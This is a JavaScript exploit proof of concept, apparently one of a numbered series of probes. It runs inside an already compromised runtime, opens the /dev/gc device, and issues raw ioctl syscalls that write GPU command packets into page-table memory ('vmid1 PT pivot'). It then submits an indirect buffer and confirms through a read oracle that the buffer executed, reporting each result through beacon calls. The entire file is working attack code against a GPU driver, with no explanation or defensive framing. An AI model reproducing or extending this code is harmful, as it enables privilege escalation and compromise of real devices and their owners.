// probe469 — vmid1 PT pivot with batched frames (max 2 frames between oracle
// reads; probe468 queued 9 and everything after the first read went inert).
//
// IB (6 dwords) at 0xf800144000 = COPY_DATA src_sel=2 from sentinel B
// (0xf800144200 = 0x12345678) into register 0x226e.
// Sentinel A (0xf800144100 = 0xAAAAAAAA) is verified before the SET; after the
// SET+submit the same oracle must become 0x12345678 if the IB executed.
//
// R0 open | R1..R9 IB dwords in pairs + READ | R10 wA | R11 RD | R12 wB |
// R13 RD | R14 tcread A | R15 RD (expect A) | R16 SET 0x28ed | R17 RD |
// R18 submit | R19 RD (expect B) | R20 summary
globalThis.POC_ROUNDS = 21;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133, SUBMIT = 0xc0108102;
const IB_LO = 0x00144000, IB_HI = 0x000000f8;
const A_LO = 0x00144100, B_LO = 0x00144200;
const IB = [0xc0044000, 0x00100002, B_LO, IB_HI, 0x0000226e, 0x00000000];
let P = 0, F = 0, C = 0, ro = 0, fd = -1, submitBuf = 0, ibRec = 0;
let verifyA = -1, post = -1, subRet = -2, subErr = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function ibtail(F) {
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
}
function wrframe(value, lo, hi) {
  zero(F); ibtail(F);
  write32(F + 0x04, 0xc0033700); write32(F + 0x08, 0x00000200);
  write32(F + 0x0c, lo); write32(F + 0x10, hi); write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000); write32(F + 0x1c, 0);
}
function tcread(lo, hi) {
  zero(F); ibtail(F);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo); write32(F + 0x14, hi); write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0);
}
function setset(reg, value) {
  zero(F); ibtail(F);
  write32(F + 0x04, 0xc0016800); write32(F + 0x08, reg - 0x2000);
  write32(F + 0x0c, value); write32(F + 0x10, 0xc0031000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  submitBuf = malloc(0x10); write32(submitBuf + 0, 0); write32(submitBuf + 4, 1);
  ibRec = malloc(0x10);
  write32(ibRec + 0, 0xc0023f00); write32(ibRec + 4, IB_LO); write32(ibRec + 8, IB_HI); write32(ibRec + 12, 6);
  write64(submitBuf + 8, BigInt(ibRec));
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  // IB dword writes are rounds 1..8; round 9 is a flush.
  if (R >= 1 && R <= 8) {
    const i = R - 1;
    const idx = [0, 1, 0, 2, 3, 0, 4, 5][i]; // 0 means: this round is a READ
    if (i === 2 || i === 5) return [RD('r' + i), ER];
    wrframe(IB[idx], IB_LO + idx * 4, IB_HI);
    return [FR('w' + idx), CL('x' + idx), ER];
  }
  if (R === 9) return [RD('r9'), ER];
  if (R === 10) { wrframe(0xAAAAAAAA, A_LO, IB_HI); return [FR('wa'), CL('xa'), ER]; }
  if (R === 11) return [RD('rA'), ER];
  if (R === 12) { wrframe(0x12345678, B_LO, IB_HI); return [FR('wb'), CL('xb'), ER]; }
  if (R === 13) return [RD('rB'), ER];
  if (R === 14) { tcread(A_LO, IB_HI); return [FR('ca'), CL('xca'), ER]; }
  if (R === 15) return [RD('rv'), ER];
  if (R === 16) { setset(0x28ed, 0x64de0005); return [FR('set'), CL('xset'), ER]; }
  if (R === 17) return [RD('rs'), ER];
  if (R === 18) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, SUBMIT, submitBuf], tag: 'sub' }, ER];
  if (R === 19) return [RD('rp'), ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P469O', `fd=${fd}`); return false; }
  if (R === 3 || R === 6 || R === 9 || R === 11 || R === 13) { beacon('P469R' + R, `o=0x${oracle().toString(16)}`); return false; }
  if (R === 15) { verifyA = oracle(); beacon('P469A', `A=0x${verifyA.toString(16)}`); return false; }
  if (R === 18) {
    subRet = n(v[1]);
    try { const ep = BigInt.asIntN(64, v[2]); if (ep > 0n) subErr = read_uint32(read_memory(Number(ep), 4, 'P469E'), 0); } catch (e) {}
    return false;
  }
  if (R === 19) { post = oracle(); beacon('P469C', `post=0x${post.toString(16)}|sub=${subRet}/e${subErr}`); return false; }
  if (R === 20) {
    const ok = post === 0x12345678 ? 1 : 0;
    beacon('P469', `A=0x${verifyA.toString(16)}|post=0x${post.toString(16)}|sub=${subRet}/e${subErr}|ok=${ok}`);
    return false;
  }
  return false;
}
function poc_finish() {}
